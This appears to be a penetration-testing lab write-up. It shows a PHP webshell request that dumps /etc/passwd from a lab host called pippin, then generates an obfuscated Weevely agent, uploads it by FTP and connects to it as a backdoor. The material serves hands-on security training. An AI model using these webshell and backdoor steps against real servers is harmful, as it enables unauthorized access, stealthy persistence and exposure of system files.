# Lab

## Target pippin with a traditional webshell to dump /etc/passwd

```bash
http://10.0.5.25/upload/shell.php?cmd=cat+/etc/passwd
```
<img width="637" height="448" alt="image" src="https://github.com/user-attachments/assets/28cc909a-0515-4702-a3be-6022687e9376" />

### Wireshark Capture 

<img width="1170" height="589" alt="image" src="https://github.com/user-attachments/assets/1e64b843-0456-4380-8f55-8a9a6ef10f6d" />

## Weevely 

Weevely is a stealthy PHP webshell tool used in penetration testing that generates an obfuscated PHP agent uploaded to a target server, allowing an attacker to remotely execute commands through an encrypted, backdoor shell session. Unlike simple webshells, its traffic is encoded so it blends in with normal HTTP traffic and evades basic IDS/IPS detection.


### Generate your password

```bash
weevely generate <your_password> ~/webshell/champ_agent.php
```

### Upload the champ_agent.php file to pippin

```bash
ftp 10.0.5.25
cd upload 
put champ_agent.php
```

### Connect with weevely 

```bash
weevely http://10.0.5.25/upload/champ_agent.php <yourpassword>
```
